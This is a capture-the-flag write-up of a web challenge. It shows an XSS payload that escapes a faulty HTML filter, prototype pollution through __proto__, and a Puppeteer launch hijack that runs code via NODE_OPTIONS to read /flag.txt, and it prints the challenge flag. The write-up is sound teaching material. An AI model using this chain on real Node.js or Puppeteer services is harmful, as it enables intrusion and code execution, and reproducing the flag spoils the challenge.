# Fishies

**Platypwn 2026**

**Category:** Web  
**Challenge:** Fishies

### Overview

Fish Pond lets users add ASCII fish and report them for review. Reporting a fish launches a Puppeteer browser with an administrator cookie and opens the fish page. I chained a broken HTML escape routine, an unsafe recursive merge, and inherited Puppeteer launch options to read `/flag.txt`.

The exploit chain is:

```text
Fish markup injection
    → XSS in the administrator's browser
    → prototype pollution in the Node.js process
    → Puppeteer launches npm with attacker-controlled NODE_OPTIONS
    → Node.js reads /flag.txt and posts it back as a fish
```

### The XSS

The fish page places the submitted ASCII inside a `<pre>` element in a `<template>`. Its custom `escape()` function tries to replace `<` and `>`, but it edits the string while iterating with indices from the original string. I used a crafted sequence of tags to break out of the `<pre>` and `<template>` and place a script in the document:

```text
<</pre x=<><</section x=<><</template x=<><<script x=<>
```

When a fish is reported, the bot visits its hash URL with the administrator cookie. That gave my injected script access to the admin-only fish data endpoint.

One detail matters: the escape routine also changes `>` characters inside JavaScript to `&gt;`. Character references are not decoded inside a script element, so arrow functions become invalid JavaScript (`=&gt;`). I used regular `function` syntax and avoided literal angle brackets in the script body.

### Prototype pollution

The admin endpoint merges incoming fish data recursively:

```js
function combine(target, source) {
  if (!obj(target) || !obj(source)) return target;
  for (const key of Object.keys(source)) {
    if (obj(source[key])) {
      if (!target[key]) target[key] = {};
      combine(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

It does not reject `__proto__`. I used a JSON body containing that key to make `combine()` recurse into the target object's prototype. Since `fishData` is stored server-side, the pollution affects the Node.js process, not just the browser page.

### Turning pollution into code execution

The review handler launches Puppeteer with fixed Chrome arguments. However, Puppeteer also reads launch options such as `executablePath` and `env`. Those missing own properties can be resolved through the polluted `Object.prototype`.

I set the inherited launch options to:

```json
{
  "__proto__": {
    "executablePath": "/usr/local/bin/npm",
    "env": {
      "PATH": "/usr/local/bin:/usr/bin:/bin",
      "HOME": "/tmp",
      "NODE_OPTIONS": "--import=data:text/javascript,..."
    }
  }
}
```

I first tried `node` as the executable, but that failed: Node treated Chrome's launch arguments as invalid Node options. The npm launcher runs a Node script first, then passes along its arguments. Node processes `NODE_OPTIONS` before that script, so the `--import` data URL executes before npm handles the Chrome arguments.

### Reading the flag

I used the imported module to read `/flag.txt` through Node's filesystem API and post the value to the local fish API:

```js
import fs from 'node:fs';

const value = fs.readFileSync('/flag.txt', 'utf8').trim();

await fetch('http://127.0.0.1:80/api/fish', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({ascii: 'FLAG:' + value, fishData: {}})
});
```

Two reviews were necessary. I reported the XSS fish first to pollute the server-side prototype. I then triggered another review so the next Puppeteer launch would inherit `executablePath` and `env`. The npm process loaded my module through `NODE_OPTIONS`, and the flag appeared in a new fish entry.

### Flag

```text
PP{h1jack1ng_th3_d3bugg3r_w1th_f1sh13s::enPnlILg5WTd}
```

### Takeaway

The key issue was the trust boundary between untrusted fish data and Puppeteer configuration. Once the recursive merge polluted `Object.prototype`, options that the review handler never explicitly set could still influence which executable Puppeteer launched and which environment it inherited. Filtering only the visible HTML input was not enough; the server also needed to keep user-controlled data out of prototype chains and process-launch settings.
